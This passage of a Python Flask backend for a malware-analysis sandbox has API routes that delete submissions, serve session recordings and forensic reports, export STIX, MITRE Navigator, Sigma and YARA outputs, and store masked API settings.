    candidate_dir = os.path.realpath(os.path.join(SUBMISSIONS_DIR, safe_tid))
    if candidate_dir.startswith(sub_base_real + os.sep):
        dirs_to_remove.add(candidate_dir)

    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT work_dir FROM submissions WHERE task_id = ?", (safe_tid,))
        row = cur.fetchone()
        if row and row["work_dir"]:
            db_dir = os.path.realpath(row["work_dir"])
            if db_dir.startswith(sub_base_real + os.sep):
                dirs_to_remove.add(db_dir)
        cur.execute("DELETE FROM submissions WHERE task_id = ?", (safe_tid,))
        deleted_rows = cur.rowcount
        cur.execute("DELETE FROM similarity_index WHERE task_id = ?", (safe_tid,))
        conn.commit()
        conn.close()

    removed_files_count = 0
    for dpath in dirs_to_remove:
        if os.path.isdir(dpath):
            try:
                for _, _, files in os.walk(dpath):
                    removed_files_count += len(files)
                shutil.rmtree(dpath, ignore_errors=True)
            except Exception as e:
                return jsonify({"error": f"Falha ao remover diretório: {e}"}), 500

    return jsonify({
        "ok": True,
        "deleted_task_id": safe_tid,
        "deleted_db_record": deleted_rows > 0,
        "removed_files_count": removed_files_count
    })


@app.route("/api/submissions", methods=["DELETE"])
@app.route("/api/submissions/clear", methods=["POST", "DELETE"])
def api_clear_all_submissions():
    sub_base_real = os.path.realpath(SUBMISSIONS_DIR)
    removed_dirs = 0
    removed_files = 0

    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("DELETE FROM submissions")
        deleted_rows = cur.rowcount
        cur.execute("DELETE FROM similarity_index")
        conn.commit()
        conn.close()

    if os.path.isdir(sub_base_real):
        for entry in os.listdir(sub_base_real):
            full_p = os.path.realpath(os.path.join(sub_base_real, entry))
            if full_p.startswith(sub_base_real + os.sep) and os.path.isdir(full_p):
                for _, _, files in os.walk(full_p):
                    removed_files += len(files)
                shutil.rmtree(full_p, ignore_errors=True)
                removed_dirs += 1

    return jsonify({
        "ok": True,
        "deleted_db_records": deleted_rows,
        "removed_directories": removed_dirs,
        "removed_files": removed_files
    })


@app.route("/api/submission/<task_id>/video")
def api_get_video(task_id):
    work_dir = _safe_work_dir(task_id)
    video_path = os.path.join(work_dir, "session_recording.mp4") if work_dir else ""
    if not video_path or not os.path.isfile(video_path):
        return jsonify({"error": "Vídeo ainda não disponível"}), 404
    return send_file(video_path, mimetype="video/mp4", as_attachment=request.args.get("download") == "1", download_name=f"{task_id}_session.mp4")


@app.route("/api/submission/<task_id>/screenshot")
def api_get_screenshot(task_id):
    work_dir = _safe_work_dir(task_id)
    img_path = os.path.join(work_dir, "session_keyframe.png") if work_dir else ""
    if not img_path or not os.path.isfile(img_path):
        return jsonify({"error": "Screenshot não disponível"}), 404
    return send_file(img_path, mimetype="image/png")


@app.route("/api/submission/<task_id>/pdf")
def api_get_pdf(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    pdf_path = os.path.join(work_dir, "forensic_report.pdf")
    telemetry = _load_report_json(work_dir)
    if (request.args.get("refresh") == "1" or not os.path.isfile(pdf_path)) and telemetry:
        try:
            generate_pdf_report(telemetry, pdf_path)
        except Exception:
            pass
    if not os.path.isfile(pdf_path):
        return jsonify({"error": "PDF não disponível"}), 404
    return send_file(pdf_path, mimetype="application/pdf", as_attachment=True, download_name=f"{task_id}_forensic_report.pdf", max_age=0)


@app.route("/api/submission/<task_id>/markdown")
def api_get_markdown(task_id):
    work_dir = _safe_work_dir(task_id)
    md_path = os.path.join(work_dir, "report.md") if work_dir else ""
    if not md_path or not os.path.isfile(md_path):
        return jsonify({"error": "Relatório Markdown não disponível"}), 404
    return send_file(md_path, mimetype="text/markdown", as_attachment=True, download_name=f"{task_id}_report.md")


@app.route("/api/submission/<task_id>/json")
def api_get_json_bundle(task_id):
    work_dir = _safe_work_dir(task_id)
    json_path = os.path.join(work_dir, "report.json") if work_dir else ""
    if not json_path or not os.path.isfile(json_path):
        return jsonify({"error": "JSON não disponível"}), 404
    return send_file(json_path, mimetype="application/json", as_attachment=True, download_name=f"{task_id}_tartarus_report.json")


@app.route("/api/submission/<task_id>/stix")
def api_get_stix_bundle(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    stix_path = os.path.join(work_dir, "stix21_bundle.json")
    if not os.path.isfile(stix_path):
        telemetry = _load_report_json(work_dir)
        if not telemetry:
            return jsonify({"error": "Telemetria não disponível"}), 404
        with open(stix_path, "w", encoding="utf-8") as f:
            json.dump(build_stix21_bundle(telemetry), f, ensure_ascii=False, indent=2)
    return send_file(stix_path, mimetype="application/json", as_attachment=True, download_name=f"{task_id}_stix21.json")


@app.route("/api/submission/<task_id>/navigator")
def api_get_mitre_navigator(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    nav_path = os.path.join(work_dir, "mitre_navigator_layer.json")
    if not os.path.isfile(nav_path):
        telemetry = _load_report_json(work_dir)
        if not telemetry:
            return jsonify({"error": "Telemetria não disponível"}), 404
        with open(nav_path, "w", encoding="utf-8") as f:
            json.dump(build_mitre_navigator_layer(telemetry), f, ensure_ascii=False, indent=2)
    return send_file(nav_path, mimetype="application/json", as_attachment=True, download_name=f"{task_id}_mitre_navigator.json")


@app.route("/api/submission/<task_id>/sigma")
def api_get_sigma_rule(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    sigma_path = os.path.join(work_dir, "sigma_rule.yml")
    if not os.path.isfile(sigma_path):
        telemetry = _load_report_json(work_dir)
        if not telemetry:
            return jsonify({"error": "Telemetria não disponível"}), 404
        with open(sigma_path, "w", encoding="utf-8") as f:
            f.write(build_sigma_rule_yaml(telemetry))
    return send_file(sigma_path, mimetype="text/yaml", as_attachment=True, download_name=f"{task_id}_sigma.yml")


@app.route("/api/submission/<task_id>/yara")
def api_get_yara_rule(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    yara_path = os.path.join(work_dir, "detection_rule.yar")
    if not os.path.isfile(yara_path):
        telemetry = _load_report_json(work_dir)
        if not telemetry:
            return jsonify({"error": "Telemetria não disponível"}), 404
        with open(yara_path, "w", encoding="utf-8") as f:
            f.write(build_enhanced_yara_rule(telemetry))
    return send_file(yara_path, mimetype="text/plain", as_attachment=True, download_name=f"{task_id}_rule.yar")


@app.route("/api/submission/<task_id>/unified")
def api_get_unified_sandbox(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    u_path = os.path.join(work_dir, "unified_sandbox_report.json")
    if not os.path.isfile(u_path):
        telemetry = _load_report_json(work_dir)
        if not telemetry:
            return jsonify({"error": "Telemetria não disponível"}), 404
        with open(u_path, "w", encoding="utf-8") as f:
            json.dump(export_unified_sandbox_schema(telemetry), f, ensure_ascii=False, indent=2)
    return send_file(u_path, mimetype="application/json", as_attachment=True, download_name=f"{task_id}_unified_sandbox.json")


@app.route("/api/settings", methods=["GET", "POST"])
def api_settings():
    allowed_keys = (
        "ai_provider", "ai_model", "ai_base_url", "ai_api_key", "sandbox_duration_sec",
        "enable_external_ti", "vt_api_key", "threatlocker_url", "auto_block_threatlocker",
        "telegram_bot_token", "telegram_chat_id", "webhook_url",
    )
    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        if request.method == "POST":
            data = request.get_json(force=True) or {}
            for k in allowed_keys:
                if k in data:
                    val = str(data[k])
                    if k in ("ai_api_key", "vt_api_key", "telegram_bot_token") and (val.endswith("...") or val == "***"):
                        continue
                    cur.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (k, val))
            conn.commit()
        cur.execute("SELECT key, value FROM settings")
        cfg = {r["key"]: r["value"] for r in cur.fetchall()}
        conn.close()

    masked = dict(cfg)
    for secret_k in ("ai_api_key", "vt_api_key", "telegram_bot_token"):
        if masked.get(secret_k):
            masked[f"{secret_k}_configured"] = True
            masked[secret_k] = masked[secret_k][:6] + "..." if len(masked[secret_k]) > 6 else "***"
        else:
            masked[f"{secret_k}_configured"] = False
    return jsonify({"settings": masked})


init_db()

if __name__ == "__main__":
    port = int(os.environ.get("TARTARUS_PORT", "9550"))
    print(f"[*] HeavyScan Tartarus Sandbox listening on http://0.0.0.0:{port}")
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
